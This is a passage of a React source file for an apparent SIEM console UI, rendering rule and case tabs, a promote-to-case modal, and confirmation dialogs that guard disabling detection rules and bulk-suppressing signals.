              tabInstant={tabInstant}
              onViewSignals={() => switchTab('signals')}
              onFilterSignalsByEntity={(entityId) => {
                const q = `entity_id == "${entityId}"`;
                setSignalSiqlFilter(q);
                switchTab('signals', false, { filter: q });
              }}
              onOpenRule={(ruleId) => switchTab('rules', false, { ruleId })}
              onPivotExplorer={onPivotExplorer}
              onCopyEntityId={(entityId) => void copy(entityId, `entity:${entityId}`)}
            />
          )}
        </TabsPanel>

        <TabsPanel value="rules">
          {tab === 'rules' && (
            <RulesTab
              rules={rules}
              rulesLoading={rulesLoading}
              selectedRuleId={selectedRuleId}
              ruleYaml={ruleYaml}
              spansJson={spansJson}
              logsJson={logsJson}
              replayResult={replayResult}
              replaying={replaying}
              isDemo={isDemo}
              isCompactSplit={isCompactSplit}
              tabInstant={tabInstant}
              onSelectRule={(r) => {
                userEditedYamlRef.current = false;
                setSelectedRuleId(r.id);
                setRuleYaml(r.yaml_body);
                onSyncRoute?.({ tab: 'rules', ruleId: r.id, replace: false });
              }}
              onNewRule={handleNewRule}
              onRuleYamlChange={(nextVal) => {
                userEditedYamlRef.current = true;
                setRuleYaml(nextVal);
              }}
              onSpansJsonChange={setSpansJson}
              onLogsJsonChange={setLogsJson}
              onLoadSampleAttack={handleLoadSampleAttack}
              onSaveRule={() => void handleSaveRule(true)}
              onRequestDisableRule={setPendingDisableRule}
              onRunReplay={() => void handleRunReplay()}
              onCopyYaml={(yaml) => void copy(yaml, 'rule-yaml')}
            />
          )}
        </TabsPanel>

        <TabsPanel value="cases">
          {tab === 'cases' && (
            <CasesTab
              cases={cases}
              casesLoading={casesLoading}
              selectedCaseId={selectedCaseId}
              caseDetail={caseDetail}
              caseDetailLoading={caseDetailLoading}
              commentText={commentText}
              isDemo={isDemo}
              isCompactSplit={isCompactSplit}
              tabInstant={tabInstant}
              onSelectCase={(caseId) => {
                setSelectedCaseId(caseId);
                onSyncRoute?.({ tab: 'cases', caseId, replace: false });
              }}
              onCaseStatus={handleCaseStatus}
              onCommentTextChange={setCommentText}
              onAddComment={handleAddComment}
              onJumpToSignals={() => switchTab('signals')}
              onJumpToTrace={onJumpToTrace}
              onPivotExplorer={onPivotExplorer}
              onCopyIoc={(ioc) => void copy(ioc, `ioc:${ioc}`)}
            />
          )}
        </TabsPanel>
      </Tabs>

      <PromoteCaseModal
        open={promoteSignals.length > 0}
        onClose={() => setPromoteSignals([])}
        ariaLabel="Promote Signal to Case"
        heading={`Promote ${
          promoteSignals.length > 1 ? `${promoteSignals.length} signals` : 'signal'
        } to case`}
        initialTitle={promoteDefaultTitle}
        initialAssignee="soc-analyst@siembox.com"
        initialDescription={promoteDefaultDesc}
        notesLabel="Description"
        notesRows={3}
        submitLabel="Create Case"
        submitting={promoteSubmitting}
        onSubmit={handlePromoteSubmit}
      />

      {/* Guarded Rule Disable Confirmation */}
      <AlertDialog
        open={Boolean(pendingDisableRule)}
        onOpenChange={(nextOpen, details) => {
          if (!nextOpen) {
            if (details.returnValue === 'confirm' && pendingDisableRule) {
              const allowed = guardAgentChange(details, {
                isDemo,
                requireConfirm: true,
                confirmed: true,
                label: `Disable rule ${pendingDisableRule.id}`,
              });
              if (allowed) {
                void handleSaveRule(false);
              }
            }
            setPendingDisableRule(null);
          }
        }}
      >
        <AlertDialogBackdrop />
        <AlertDialogContent>
          <AlertDialogTitle>Disable detection rule</AlertDialogTitle>
          <AlertDialogDescription>
            Disable "{pendingDisableRule?.title}" in the live SIEM correlation engine?
          </AlertDialogDescription>
          <div>
            <AlertDialogClose value="cancel">Cancel</AlertDialogClose>
            <AlertDialogClose
              value="confirm"
              data-agent-confirm={`Disable detection rule ${pendingDisableRule?.title ?? ''}`}
            >
              Disable Rule
            </AlertDialogClose>
          </div>
        </AlertDialogContent>
      </AlertDialog>

      {/* Guarded Bulk Signal Resolve / Suppress Confirmation */}
      <AlertDialog
        open={Boolean(pendingBulkSignalAction)}
        onOpenChange={(nextOpen, details) => {
          if (!nextOpen) {
            if (details.returnValue === 'confirm' && pendingBulkSignalAction) {
              const allowed = guardAgentChange(details, {
                isDemo,
                requireConfirm: true,
                confirmed: true,
                label: `Bulk ${pendingBulkSignalAction.action} ${pendingBulkSignalAction.ids.length} signals`,
              });
              if (allowed) {
                void handleBulkTriage(pendingBulkSignalAction.ids, 'benign', {
                  suppress: pendingBulkSignalAction.action === 'suppress',
                });
              }
            }
            setPendingBulkSignalAction(null);
          }
        }}
      >
        <AlertDialogBackdrop />
        <AlertDialogContent>
          <AlertDialogTitle>
            {pendingBulkSignalAction?.action === 'suppress'
              ? 'Suppress selected signals'
              : 'Resolve selected signals'}
          </AlertDialogTitle>
          <AlertDialogDescription>
            Mark {pendingBulkSignalAction?.ids.length ?? 0} selected signal
            {(pendingBulkSignalAction?.ids.length ?? 0) === 1 ? '' : 's'} as benign
            {pendingBulkSignalAction?.action === 'suppress'
              ? ' and hide them from the active queue'
              : ''}
            ?
          </AlertDialogDescription>
          <div>
            <AlertDialogClose value="cancel">Cancel</AlertDialogClose>
            <AlertDialogClose
              value="confirm"
              data-agent-confirm={`${
                pendingBulkSignalAction?.action === 'suppress' ? 'Suppress' : 'Resolve'
              } ${pendingBulkSignalAction?.ids.length ?? 0} signals`}
            >
              Confirm
            </AlertDialogClose>
          </div>
        </AlertDialogContent>
      </AlertDialog>
    </div>
  );
}
